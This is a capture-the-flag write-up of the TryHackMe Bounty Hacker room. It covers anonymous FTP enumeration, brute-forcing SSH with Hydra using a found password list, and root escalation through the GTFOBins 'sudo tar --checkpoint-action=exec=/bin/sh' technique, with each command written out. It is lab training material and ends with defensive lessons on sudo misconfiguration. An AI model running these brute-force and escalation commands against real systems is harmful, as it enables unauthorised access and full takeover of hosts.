# TryHackMe: Bounty Hacker

## Introduction

Bounty Hacker is a beginner-level TryHackMe room based on the Cowboy Bebop theme. The objective was to gain access to the machine, retrieve the user flag, and then escalate privileges to root to retrieve the second flag.

My approach involved port scanning, anonymous FTP enumeration, SSH password discovery with Hydra, and Linux privilege escalation through a sudo permission for `tar`.

![Bounty Hacker room screenshot](images/bounty-hacker-room.jpg)

*The room's Cowboy Bebop-themed page.*

## 1. Reconnaissance

I started by scanning the target to identify open ports and the services running on them.

The scan discovered three open TCP ports:

| Port | Service | Version |
| --- | --- | --- |
| 21 | FTP | vsftpd 3.0.5 |
| 22 | SSH | OpenSSH 8.2p1 |
| 80 | HTTP | Apache httpd 2.4.41 |

The FTP scan also revealed that anonymous login was allowed.

My full port scan took approximately 2,662 seconds. A large number of ports were filtered, meaning the target did not respond to the scan probes.

Since anonymous FTP was available, I decided to investigate it first.

## 2. FTP Enumeration

I connected to the FTP server:

```bash
ftp TARGET_IP
```

When prompted for a username, I entered:

```text
anonymous
```

The server accepted the login. Listing the directory revealed two files:

```text
locks.txt
task.txt
```

I downloaded both files using the FTP `get` command:

```text
get locks.txt
get task.txt
```

I initially tried commands such as `cat` and `less` inside the FTP prompt. They were rejected because those are shell commands, not FTP commands. The correct approach was to download the files and inspect them from my own terminal.

### Inspecting task.txt

The file contained:

```text
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

The signature at the bottom identified `lin` as a potential username.

### Inspecting locks.txt

The second file contained 26 password candidates. Since I now had a possible username and a password list, I decided to test the SSH service.

## 3. SSH Password Discovery

I used Hydra to test the passwords in `locks.txt` against SSH:

```bash
hydra -l lin -P locks.txt ssh://TARGET_IP
```

Hydra successfully identified a valid credential:

```text
login: lin
password: [REDACTED]
```

I have redacted the password from this public write-up rather than leaving a working credential in the repository.

I then connected to SSH:

```bash
ssh lin@TARGET_IP
```

After entering the discovered password, I successfully logged in as `lin`.

## 4. User Flag

After logging in, I checked the Desktop directory:

```bash
ls
```

The directory contained `user.txt`.

I read the file:

```bash
cat user.txt
```

The user flag was:

```text
flag{hidden}
```

At this point, I had obtained the initial user-level access. The next objective was to find a way to escalate my privileges.

## 5. Privilege Escalation Enumeration

I started by checking which commands my current user could execute with elevated privileges:

```bash
sudo -l
```

The output showed:

```text
User lin may run the following commands on ip-10-145-152-209:
    (root) /bin/tar
```

This meant that `lin` was permitted to execute `/bin/tar` as root.

I also checked for SUID binaries:

```bash
find / -type f -perm -4000 2>/dev/null
```

The output included `/bin/tar`.

However, the privilege escalation method I used was based on the confirmed `sudo -l` permission. The SUID check and the sudo permission are separate security mechanisms. Finding a binary in the SUID list does not automatically mean it is exploitable through the same technique.

## 6. Exploiting the tar Permission

I searched GTFOBins for `tar` and found that it can execute a command through its checkpoint-action functionality.

The command I used was:

```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

The important options are:

- `-c`: Create an archive.
- `-f`: Specify the archive file.
- `/dev/null`: Use the null device as the archive destination and input.
- `--checkpoint=1`: Trigger a checkpoint after one archive record.
- `--checkpoint-action=exec=/bin/sh`: Execute `/bin/sh` when the checkpoint is reached.

Because `tar` was executed through `sudo`, the command it launched ran with the elevated privileges granted to `tar`. This gave me a root shell.

I verified the result by checking my identity with:

```bash
id
```

This is privilege escalation through an overly permissive sudo configuration. The problem was not that `tar` itself was broken. The problem was allowing an ordinary user to execute a binary as root when that binary has a feature capable of launching another program.

## 7. Root Flag

After obtaining the root shell, I searched for the root flag:

```bash
find / -name "*root.txt*" 2>/dev/null
```

The file was located at:

```text
/root/root.txt
```

I read it:

```bash
cat /root/root.txt
```

The root flag was:

```text
flag{hidden}
```

With that, I had completed the room.

## 8. Attack Chain Summary

| Stage | Finding or action | Result |
| --- | --- | --- |
| Reconnaissance | Nmap scan | FTP, SSH, and HTTP discovered |
| Enumeration | Anonymous FTP | Downloaded `task.txt` and `locks.txt` |
| Username discovery | `task.txt` | Identified `lin` |
| Password discovery | Hydra and `locks.txt` | Found the SSH password |
| Initial access | SSH | Logged in as `lin` |
| User flag | `user.txt` | Retrieved user flag |
| Privilege enumeration | `sudo -l` | Found permission to run `/bin/tar` as root |
| Privilege escalation | GTFOBins tar technique | Obtained root shell |
| Root flag | `/root/root.txt` | Retrieved root flag |

## 9. What I Learned

This room helped me understand how several basic enumeration techniques can work together.

- **Nmap:** Identifying exposed services gives me a starting point for enumeration.
- **Anonymous FTP:** Misconfigured FTP access can expose files that reveal useful information.
- **Hydra:** A wordlist can be used to test credentials against an exposed authentication service.
- **SSH:** Valid credentials provide remote access to the target machine.
- **sudo -l:** Checking sudo permissions can reveal dangerous commands that a user is allowed to execute as root.
- **GTFOBins:** Legitimate system binaries can become privilege escalation paths when administrators grant them excessive permissions.

The most important lesson from the privilege escalation stage is that granting unrestricted sudo access to a binary can be dangerous, even when that binary is a normal system utility.

## References

- [GTFOBins: tar](https://gtfobins.github.io/gtfobins/tar/#sudo)
- [Bounty Hacker walkthrough by Farhan](https://github.com/farhansec/CTF-Writeups/blob/main/TryHackme/bountyhacker_writeup.md)
- [Bounty Hacker walkthrough by Shounak Das](https://shounakdas.netlify.app/blog/2025-03-22-thm-bounty-hunter-writeup/)
